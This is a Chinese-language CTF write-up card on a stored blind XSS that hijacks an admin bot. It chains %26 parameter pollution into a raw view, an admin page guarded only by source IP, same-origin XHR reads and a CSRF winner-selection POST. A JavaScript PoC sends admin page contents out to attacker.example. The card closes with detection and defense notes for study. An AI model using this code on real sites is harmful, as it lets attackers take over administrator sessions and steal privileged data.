---
id: ctf-web-stored-xss-admin-bot-param-pollution-raw-ip-auth-xhr-csrf
title: 存储型盲 XSS 打管理员 bot：分享表单参数污染（%26 注出 raw 参数）让 bot 进 raw 视图执行 XSS；admin 页只按来源 IP 鉴权，用管理员浏览器同源 XHR 读 admin 页源码并 CSRF 提交选 winner 表单
type: scenario
domain: ctf
path: ctf/web
technique: stored-xss-admin-bot-param-pollution-raw-view-ip-auth-xhr-read-source-csrf-form
tags:
- ctf
- web
- xss
- stored-xss
- blind-xss
- admin-bot
- parameter-pollution
- same-origin
- xhr
- csrf
- ip-based-auth
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1416
  verified_at: '2026-12-20T09:06:21+08:00'
  notes: 已对照原文及图01-08核对：%26 参数污染使编号变 5&raw 并进入 raw 视图、admin/competition 页按 IP 鉴权、同源 XHR 读 admin 源码并 POST userid=100&submit=1 选 winner、图08 答案页均一致。已修正两处：原文只说作者等待半小时管理员未访问，未说普通分享按转义渲染（已改为忠实表述）；移除题目界面标签改为通用『编号』。
url: /docs/ctf/web/ctf-web-stored-xss-admin-bot-param-pollution-raw-ip-auth-xhr-csrf/
draft: false
kb_aliases:
- 参数污染让 bot 进 raw 视图
- IP 鉴权 admin 页 同源 XHR
- 盲 XSS 读 admin 页面源码
- CSRF 提交选 winner 表单
- pad=5%26raw
- 管理员 bot raw 模式 存储 XSS
---

## 一句话结论

分享类站点把用户内容编辑后“分享”给管理员查看：直接保存/分享后管理员 bot 并未访问（原文作者等待半小时无果），把分享表单的 action 改成 `?page=idea&pad=5%26raw` 后，分享项编号变成 `5&raw`，管理员点开时拼出的 URL 为 `?page=view&owner=100&pad=5&raw`（多出 `raw` 参数），进入 raw 渲染视图执行存储 XSS；管理页 `?page=admin`/`?page=competition` 只按来源 IP 鉴权（非 Cookie/Session），攻击者直接访问被拒，但 XSS 在管理员浏览器里同源 XHR GET `/?page=admin` 能读回完整 HTML，发现 `Select a Winner` 表单（action `?page=admin`、字段 `userid`）后 XHR POST `userid=<自己>&submit=1` 把自己设为 winner，再访问 `?page=competition` 拿到答案。

## 原理

- **存储 XSS 入口与强过滤**：编辑功能把 `<script>`、`<img src=# onload=...>`、`<tag onxxx=...>` 等常见 XSS 向量过滤掉（`<iframe src=.>` 能保存并在 viewer 的 raw 中生效，但无法借它加载外部脚本）；用 `<link/rel=import href=https:\\<攻击者>\background.html>`（HTML Imports，无引号、反斜杠代斜杠）绕过并在查看时执行（详见配套卡）。
- **为什么需要参数污染**：原文作者直接保存/分享后等待半小时也没有管理员（bot）来访问；载荷在查看页的 raw 视图（URL 带 `raw` 参数）中确认会执行（原文用 `<iframe src=.>` 与 `<link rel=import>` 均在 viewer 的 raw 中生效）。把分享表单 action 改为 `?page=idea&pad=5%26raw`（`%26` 解码为 `&`），提交后分享项编号被存成 `5&raw`；管理员点开该分享，URL 拼成 `?page=view&owner=100&pad=5&raw`，于是命中 raw 视图并执行存储的 XSS（原文弹窗 `alert(1)` 成功）。
- **管理页按来源 IP 鉴权**：`?page=admin`（Select a Winner 表单）与 `?page=competition` 对普通用户显示无权限；但鉴权是判断请求来源 IP 是否管理员（原文抓到的 admin 页面源码只在管理员 IP 下返回），不是 Cookie/Session——所以第一波只偷 Cookie 完全没有收获。
- **借管理员浏览器同源 XHR**：XSS 在管理员浏览器（管理员 IP，无头 Chrome 69 bot）里执行，同源（同 scheme/host/port）XMLHttpRequest GET `/?page=admin` 能直接读到响应 HTML 文本（同源策略允许读同源响应），把 `status+responseText` 外带到攻击者服务器即可拿到 admin 页面源码；从源码中可读出表单结构：`<form method="POST" action="?page=admin"> ... <input type="text" name="userid"> ... <button>Submit</button>`。
- **CSRF 提交管理表单**：表单无 CSRF token；再用 XHR POST `/?page=admin`，`Content-Type: application/x-www-form-urlencoded`，body `userid=100&submit=1`（原文把 userid 设成自己的），管理员会话/IP 上下文下服务端返回 `A winner was chosen.`——自己的投稿被设为 winner。
- **取答案**：随后访问 `?page=competition`，页面显示 `Congratulations you won!` 与答案（原文图 8）。
- **本质**：IP 白名单只挡“攻击者自己发起的请求”，挡不住“借管理员浏览器、从管理员网络位置发出的同源请求”；管理页与用户内容同源且无 token 时，盲 XSS 等价于管理员权限。

## 触发条件

- 存储型 XSS 点 + 管理员/审核 bot 会访问用户分享的内容（bot 运行在管理员被信任的网络位置）。
- 查看页存在由 URL 参数控制的原始渲染模式（如 `raw`），且分享/查看链接的某参数值可拼接出额外查询参数（`%26` 参数污染）。
- 管理页面与用户内容同源；管理权限按来源 IP（或每请求 IP 判定）而非会话 + CSRF token；管理表单无 token 或同源可读 token。
- 管理员 bot 的浏览器同源策略正常（同源 XHR 可读响应）。

## 利用步骤

1. 注册账号，定位编辑 + 分享功能；确认管理员会查看分享内容。
2. 绕过过滤植入存储 XSS（本例 `<link/rel=import ...>`），先用 `alert(1)` 验证能执行。
3. 修改分享表单的 action（F12 改表单或直接构造请求）为 `?page=idea&pad=5%26raw`，使分享项编号/参数变成 `5&raw`，确认列表显示编号 `5&raw`。
4. 管理员 bot 打开分享 → URL 变为 `?page=view&owner=<uid>&pad=5&raw` → raw 视图渲染 → XSS 执行。
5. XSS 内同源 XHR GET `/?page=admin`（相对路径），把 `this.status` 与 `this.responseText` POST 外带到攻击者服务器（原文 `/GET1<status>`）。
6. 解析 admin 页面源码，得到表单 action（`?page=admin`）与字段名（`userid`）。
7. XHR POST `/?page=admin`，`Content-Type: application/x-www-form-urlencoded`，body `userid=<自己的 userid>&submit=1`，外带响应（原文 `/POST<status>`）确认返回 `A winner was chosen.`。
8. 用自己的账号访问 `?page=competition`（或列表）查看 winner 页/答案。

## PoC

```javascript
// 1) 同源读 admin / competition 页面并外带状态码与响应体
function grab(path, tag) {
  var x = new XMLHttpRequest();
  x.onload = function () {
    var y = new XMLHttpRequest();
    y.open("POST", "https://attacker.example/" + tag + x.status, true);
    y.send(x.responseText);
  };
  x.open("GET", path, true);
  x.send();
}
grab("/?page=admin", "GET1");        // 读回 admin 页面源码（含 Select a Winner 表单）
grab("/?page=competition", "GET2");  // 看 competition 页当前状态

// 2) 以管理员 IP 上下文 CSRF 提交选 winner 表单
var p = new XMLHttpRequest();
p.onload = function () {
  var y = new XMLHttpRequest();
  y.open("POST", "https://attacker.example/POST" + p.status, true);
  y.send(p.responseText);            // 期望 "A winner was chosen."
};
p.open("POST", "/?page=admin", true);
p.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
p.send("userid=100&submit=1");
```

```text
# 分享表单参数污染（HTML 片段，F12 修改表单 action 后提交，或直接 POST 同名参数）
<form id="share" method="POST" action="?page=idea&pad=5%26raw">
```

## 变体与关联

- 前置绕过：[[web-generic-xss-link-rel-import-external-html-filter-bypass]]（`<link rel=import>` 无引号/反斜杠写法过强过滤）。
- 关联：[[web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce]]（借管理员浏览器同源 XHR 以被信任的本机 IP 访问仅限本机的管理端点）、[[web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery]]（XSS 读页面源码发现隐藏接口/表单）、[[web-generic-csrf-xss-same-origin-token-iframe-bypass]]（同源 XSS 读 CSRF token 自动提交表单）、[[web-generic-ssrf-stored-xss-admin-xhr-same-origin-url-fetch-gopher-redis]]。
- 变体：参数污染可用 `%26`/`%2526`（视解码层数）；触发原始渲染的参数名常见 `raw`/`debug`/`view`/`format`；IP 鉴权也可用 `X-Forwarded-For` 等头伪造，若服务端只信头则不一定需要 XSS。
- 边界：bot 不在管理白名单 IP 时读不到 admin 页；管理页若校验 session+每请求 CSRF token 且不能同源读出，则改走同源读 token 再提交；raw 视图若做输出编码，XSS 不触发。

## 检测与防御

- 检测：分享/提交接口的查询串出现 `%26` 注入的额外参数（`pad=..%26raw`）或表单 action 被篡改；存储内容出现 `<link`、`rel=import`、无引号属性与反斜杠 URL；管理员 bot 访问后出现异常对外 POST；管理页面在非管理会话/非交互 bot 中被访问。
- 防御：管理权限不要只按来源 IP 判定，管理操作强制 session + CSRF token（并绑定一次性 nonce）与二次确认；管理员 bot 使用独立最小权限账号、不要以管理员内网身份运行/不要自动渲染 raw/调试视图；用户内容输出编码 + 标签属性白名单；分享链接的参数用白名单枚举而非字符串拼接；部署 CSP；对 bot 访问加登录态与行为校验。
